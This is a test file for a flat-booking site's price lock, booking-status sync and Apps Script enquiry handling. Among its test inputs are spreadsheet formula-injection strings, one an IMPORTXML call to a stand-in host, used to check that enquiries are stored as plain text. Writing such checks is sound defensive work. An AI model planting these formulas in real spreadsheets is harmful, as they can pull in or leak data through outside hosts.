import { execFileSync } from 'node:child_process'
import { beforeEach, describe, expect, it, vi } from 'vitest'
import { units } from '../src/data'
import { fetchStatuses, saveStatus } from '../src/lib/bookings'
import { lock, unlock } from '../src/lib/lockbox'
import { liveUnits, rateNote, readPrices } from '../src/lib/liveUnits'
import { bookingScript, fakeGoogle } from './fakeGoogle'

const URL_ = 'https://bookings.test/exec'
const reply = (body: unknown, status = 200) => vi.fn(() => Promise.resolve(new Response(typeof body === 'string' ? body : JSON.stringify(body), { status })))

describe('the price lock', () => {
  it('opens with the password and with nothing else', async () => {
    const box = await lock('open sesame', 'secret', 1000)
    expect(JSON.stringify(box)).not.toContain('secret')
    expect(await unlock('open sesame', box)).toBe('secret')
    expect(await unlock('Open sesame', box)).toBeNull()
    expect(await unlock('', box)).toBeNull()
  })
})

describe('what goes to GitHub', () => {
  it('leaves out the folder with the password and the rate', () => {
    expect(execFileSync('git', ['check-ignore', 'private/staff.json', 'private/Code.gs'], { encoding: 'utf8' }).trim().split('\n')).toHaveLength(2)
    expect(execFileSync('git', ['ls-files', 'private'], { encoding: 'utf8' })).toBe('')
  })
})

describe('flats as shown', () => {
  const flat = (list: typeof units, id: string) => list.find((u) => u.id === id)!

  it('keep their prices to themselves until the lock is open', () => {
    expect(flat(units, '7A').price).toBe('locked')
    expect(flat(units, '1F1').price).toBeNull()
  })

  it('get the rate, or a price of their own, once it is open', () => {
    const open = liveUnits({}, { pricePerSqft: 1000, flatPrices: { '7B': 2_400_000 } })
    expect(flat(open, '7A').price).toBe(1_220_000)
    expect(flat(open, '7C').price).toBe(899_000)
    expect(flat(open, '7B').price).toBe(2_400_000)
    expect(flat(open, '1F1').price).toBeNull()
  })

  it('take the status from the shared booking list where it has one', () => {
    const was = flat(units, '7A').status
    const now = was === 'sold' ? 'available' : 'sold'
    const list = liveUnits({ '7A': now }, null)
    expect(flat(list, '7A').status).toBe(now)
    expect(flat(list, '7B').status).toBe(flat(units, '7B').status)
  })

  it('say how a price was worked out, but only to staff and only for a flat sold at the rate', () => {
    const prices = { pricePerSqft: 1000, flatPrices: { '7B': 2_400_000 } }
    const open = liveUnits({}, prices)
    expect(rateNote(flat(open, '7A'), prices)).toBe('₹1,000 × 1,220 sq ft super built-up area')
    expect(rateNote(flat(open, '7B'), prices)).toBeNull()
    expect(rateNote(flat(open, '1F1'), prices)).toBeNull()
    expect(rateNote(flat(units, '7A'), null)).toBeNull()
  })

  it('refuse a price list that is not one', () => {
    expect(readPrices('{"pricePerSqft":1000,"flatPrices":{}}')).toEqual({ pricePerSqft: 1000, flatPrices: {} })
    for (const bad of ['', '{}', '{"pricePerSqft":"x"}', null]) expect(readPrices(bad)).toBeNull()
  })
})

describe('the shared booking list, from the site', () => {
  it('is read, leaving out anything unknown', async () => {
    const send = reply({ ok: true, statuses: { '7A': 'sold', '7B': 'nonsense', '99Z': 'sold' } })
    expect(await fetchStatuses(URL_, send)).toEqual({ '7A': 'sold' })
  })

  it('counts as not loaded when the answer is missing or odd', async () => {
    expect(await fetchStatuses(URL_, reply('<html>Sign in</html>'))).toBeNull()
    expect(await fetchStatuses(URL_, reply({ ok: false }))).toBeNull()
    expect(await fetchStatuses(URL_, reply({}, 500))).toBeNull()
    expect(await fetchStatuses(URL_, () => Promise.reject(new Error('offline')))).toBeNull()
  })

  it('sends a change with the password in the body, never in the address', async () => {
    const send = reply({ ok: true, statuses: { '7A': 'sold' } })
    expect(await saveStatus(URL_, { password: 'pw', flat: '7A', status: 'sold' }, send)).toEqual({ ok: true, statuses: { '7A': 'sold' } })
    const [to, init] = send.mock.calls[0] as unknown as [string, RequestInit]
    expect(to).toBe(URL_)
    expect(JSON.parse(init.body as string)).toEqual({ password: 'pw', flat: '7A', status: 'sold' })
  })

  it('says saved only when the list confirms this very change', async () => {
    const change = { password: 'pw', flat: '7A', status: 'sold' as const }
    expect(await saveStatus(URL_, change, reply({ ok: false, error: 'password' }))).toEqual({ ok: false, error: 'password' })
    expect(await saveStatus(URL_, change, reply({ ok: false, error: 'wait' }))).toEqual({ ok: false, error: 'wait' })
    expect(await saveStatus(URL_, change, reply({ ok: true, statuses: { '7A': 'available' } }))).toEqual({ ok: false, error: 'failed' })
    expect(await saveStatus(URL_, change, reply('<html>'))).toEqual({ ok: false, error: 'failed' })
    expect(await saveStatus(URL_, change, () => Promise.reject(new Error('offline')))).toEqual({ ok: false, error: 'failed' })
  })
})

describe('the script behind the booking list', () => {
  let google: ReturnType<typeof fakeGoogle>
  let script: ReturnType<typeof bookingScript>
  const get = () => JSON.parse(script.doGet()) as { ok: boolean; statuses: Record<string, string> }
  const post = (body: unknown) =>
    JSON.parse(script.doPost({ postData: { contents: typeof body === 'string' ? body : JSON.stringify(body) } })) as { ok: boolean; error?: string; statuses?: Record<string, string> }

  beforeEach(() => {
    google = fakeGoogle()
    script = bookingScript(google.env, 'pw', { '7A': 'Open', '7B': 'Booked', '7C': 'On hold' })
  })

  it('starts with the flats as they are on the site', () => {
    expect(get()).toEqual({ ok: true, statuses: { '7A': 'available', '7B': 'sold', '7C': 'on-hold' } })
  })

  it('changes a flat for the right password, and keeps a record', () => {
    expect(post({ password: 'pw', flat: '7A', status: 'sold' }).statuses!['7A']).toBe('sold')
    expect(get().statuses['7A']).toBe('sold')
    expect(google.sheets.get('Changes')!.at(-1)!.slice(1)).toEqual(['7A', 'Open', 'Booked'])
    post({ password: 'pw', flat: '7A', status: 'available' })
    expect(get().statuses['7A']).toBe('available')
  })

  it('changes nothing for a wrong password, a strange flat or a broken message', () => {
    expect(post({ password: 'no', flat: '7A', status: 'sold' })).toEqual({ ok: false, error: 'password' })
    expect(post({ flat: '7A', status: 'sold' })).toEqual({ ok: false, error: 'password' })
    expect(post({ password: 'pw', flat: '99Z', status: 'sold' })).toEqual({ ok: false, error: 'failed' })
    expect(post({ password: 'pw', flat: '7A', status: '=HACK()' })).toEqual({ ok: false, error: 'failed' })
    expect(post('not json')).toEqual({ ok: false, error: 'failed' })
    expect(get().statuses['7A']).toBe('available')
  })

  const enquiry = { name: 'Test Buyer', phone: '+919830012345', flats: ['7A', '99Z'], question: 'Is there a lift?', visitDate: '2027-01-05', visitTime: 'morning', consent: true }

  it("keeps a customer's enquiry in a tab of its own, and tells nobody", () => {
    expect(post({ enquiry })).toEqual({ ok: true })
    const [titles, row] = google.sheets.get('Enquiries')!
    expect(titles).toEqual(['When', 'Name', 'Phone', 'Flats', 'Question', 'Visit date', 'Time of day', 'Answered by'])
    expect(row!.slice(1)).toEqual(["'Test Buyer", "'+919830012345", "'7A", "'Is there a lift?", "'2027-01-05", "'morning", ''])
    expect(script.doGet()).not.toMatch(/Test Buyer|98300|lift/)
  })

  it('never lets an enquiry become a formula, or change a flat', () => {
    expect(post({ enquiry: { ...enquiry, name: '=HACK()', question: '=IMPORTXML("https://bad.test")' }, flat: '7A', status: 'sold' })).toEqual({ ok: true })
    const row = google.sheets.get('Enquiries')!.at(-1)!
    expect(row.slice(1).filter(Boolean).every((v) => String(v).startsWith("'"))).toBe(true)
    expect(get().statuses['7A']).toBe('available')
  })

  it('refuses an enquiry without name, phone or consent, or one that is far too long', () => {
    for (const bad of [{ name: ' ' }, { name: 'x'.repeat(101) }, { phone: '12345' }, { consent: false }, { question: 'x'.repeat(1001) }, { flats: 'all' }])
      expect(post({ enquiry: { ...enquiry, ...bad } }), JSON.stringify(bad).slice(0, 40)).toEqual({ ok: false, error: 'failed' })
    expect(google.sheets.has('Enquiries')).toBe(false)
  })

  it('stops a flood of enquiries', () => {
    for (let i = 0; i < 30; i++) expect(post({ enquiry })).toEqual({ ok: true })
    expect(post({ enquiry })).toEqual({ ok: false, error: 'wait' })
    expect(post({ password: 'pw', flat: '7A', status: 'sold' }).ok).toBe(true)
  })

  it('stops listening for a while after ten wrong passwords', () => {
    for (let i = 0; i < 10; i++) expect(post({ password: `no${i}`, flat: '7A', status: 'sold' }).error).toBe('password')
    expect(post({ password: 'pw', flat: '7A', status: 'sold' })).toEqual({ ok: false, error: 'wait' })
  })

  it('understands a status typed into the sheet by hand', () => {
    get()
    google.sheets.get('Flats')![1]![1] = ' booked '
    google.cache.clear()
    expect(get().statuses['7A']).toBe('sold')
  })
})
